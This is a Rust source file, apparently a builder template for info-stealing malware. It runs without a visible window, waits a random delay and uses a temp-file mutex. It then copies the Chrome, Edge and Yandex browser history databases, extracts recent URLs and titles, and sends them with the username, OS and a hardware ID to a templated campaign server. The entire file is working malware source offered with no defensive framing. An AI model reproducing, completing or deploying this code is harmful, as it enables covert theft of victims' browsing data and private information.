#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

use directories::BaseDirs;
use rand::Rng;
use reqwest::blocking::Client;
use serde::Serialize;
use std::fs;
use std::thread;
use std::time::Duration;

const SERVER: &str = "{{SERVER}}";
const CAMPAIGN_HASH: &str = "{{CAMPAIGN_HASH}}";
const MUTEX: &str = "{{MUTEX}}";

#[derive(Serialize)]
struct Payload {
    hash: String,
    hwid: String,
    user: String,
    os: String,
    history: String,
}

fn main() {
    thread::sleep(Duration::from_secs(rand::thread_rng().gen_range(3..8)));

    let mutex_path = format!("{}\\{}", std::env::temp_dir().to_string_lossy(), MUTEX);
    if fs::OpenOptions::new().write(true).create_new(true).open(&mutex_path).is_err() {
        return;
    }

    let payload = Payload {
        hash: CAMPAIGN_HASH.to_string(),
        hwid: gen_hwid(),
        user: whoami::username(),
        os: whoami::platform().to_string(),
        history: steal_history(),
    };

    let _ = Client::builder()
        .timeout(Duration::from_secs(10))
        .build()
        .unwrap()
        .post(SERVER)
        .json(&payload)
        .send();
}

fn gen_hwid() -> String {
    format!("{:x}", md5::compute(format!("{}-{}", whoami::username(), whoami::hostname())))
}

fn steal_history() -> String {
    let mut out = String::new();
    let browsers = [
        ("Chrome", "Google/Chrome/User Data/Default/History"),
        ("Edge", "Microsoft/Edge/User Data/Default/History"),
        ("Yandex", "Yandex/YandexBrowser/User Data/Default/History"),
    ];

    if let Some(base_dirs) = BaseDirs::new() {
        let local = base_dirs.data_local_dir();
        for (name, path) in browsers {
            let db = local.join(path);
            if db.exists() {
                let tmp = std::env::temp_dir().join("h.db");
                if fs::copy(&db, &tmp).is_ok() {
                    out.push_str(&format!("\n[{}]\n", name));
                    if let Ok(conn) = rusqlite::Connection::open_with_flags(&tmp, rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY) {
                        if let Ok(mut stmt) = conn.prepare("SELECT url, title FROM urls ORDER BY last_visit_time DESC LIMIT 30") {
                            if let Ok(rows) = stmt.query_map([], |row| {
                                Ok(format!("{} | {}", row.get::<_, String>(0).unwrap_or_default(), row.get::<_, String>(1).unwrap_or_default()))
                            }) {
                                for row in rows.flatten() {
                                    out.push_str(&format!("{}\n", row));
                                }
                            }
                        }
                    }
                    let _ = fs::remove_file(tmp);
                }
            }
        }
    }
    if out.is_empty() { "Empty".to_string() } else { out }
}
